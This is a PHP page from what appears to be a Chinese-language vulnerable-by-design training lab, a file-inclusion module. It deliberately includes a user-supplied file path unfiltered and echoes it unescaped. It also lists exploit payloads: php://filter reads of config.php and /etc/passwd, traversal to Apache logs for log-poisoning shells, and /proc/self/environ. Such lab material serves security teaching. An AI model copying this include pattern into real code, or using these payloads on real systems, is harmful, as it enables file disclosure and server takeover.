<?php
session_start();
require_once '../config.php';

// LFI 漏洞模块
$msg = '';
$content = '';

// ====== 漏洞：直接包含用户指定的文件 ======
if (isset($_GET['file'])) {
    $file = $_GET['file']; // 未过滤！
    // ⚠️ 漏洞：直接 include，支持 PHP 伪协议
    if (strpos($file, 'php://') === 0) {
        // PHP伪协议读取
        $content = @file_get_contents($file);
        if ($content === false) {
            $msg = "❌ 读取失败";
        }
    } else {
        // 直接包含
        ob_start();
        $included = @include($file);
        if ($included === false) {
            $msg = "❌ 包含文件失败: $file";
            ob_end_clean();
        } else {
            $content = ob_get_clean();
        }
    }
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>📁 LFI/RFI 文件包含 - 靶场</title>
<link rel="stylesheet" href="../assets/style.css">
</head>
<body>
<div class="container">
    <h1>📁 LFI/RFI 文件包含</h1>
    <div class="vuln-card">
        <h2>📖 漏洞说明</h2>
        <p>代码使用 <code>include(\$_GET['file'])</code> 直接包含用户输入，支持本地文件包含(LFI)和PHP伪协议。</p>
    </div>
    <div class="section">
        <h2>📂 文件查看器</h2>
        <form method="GET" style="margin:15px 0;">
            <input type="text" name="file" placeholder="file.txt 或 php://filter/..." style="padding:8px;width:400px;" value="<?= isset($_GET['file']) ? htmlspecialchars($_GET['file']) : '' ?>">
            <button type="submit">查看</button>
        </form>
        <?php if ($msg): ?>
        <div style="color:#ff6644;background:#0a0e17;padding:8px;border-radius:6px;margin:10px 0;"><?= $msg ?></div>
        <?php endif; ?>
        <?php if ($content !== ''): ?>
        <div class="code-block">
            <h3>📄 文件内容</h3>
            <pre style="max-height:400px;overflow:auto;background:#0a0e17;padding:15px;border-radius:6px;font-size:12px;"><?= htmlspecialchars($content) ?></pre>
        </div>
        <?php endif; ?>
        <div class="exploit-box">
            <h3>💥 EXP</h3>
            <pre># 读取PHP源码（Base64编码）：
?file=php://filter/convert.base64-encode/resource=config.php

# 读取系统文件：
?file=php://filter/convert.base64-encode/resource=/etc/passwd

# 包含日志文件（日志注入 getshell）：
?file=/var/log/apache2/access.log
?file=../../../../../var/log/apache2/error.log

# 包含 /proc/self/environ（如果存在）：
?file=../../../../../proc/self/environ</pre>
        </div>
    </div>
    <p><a href="../">← 返回首页</a></p>
</div>
</body>
</html>
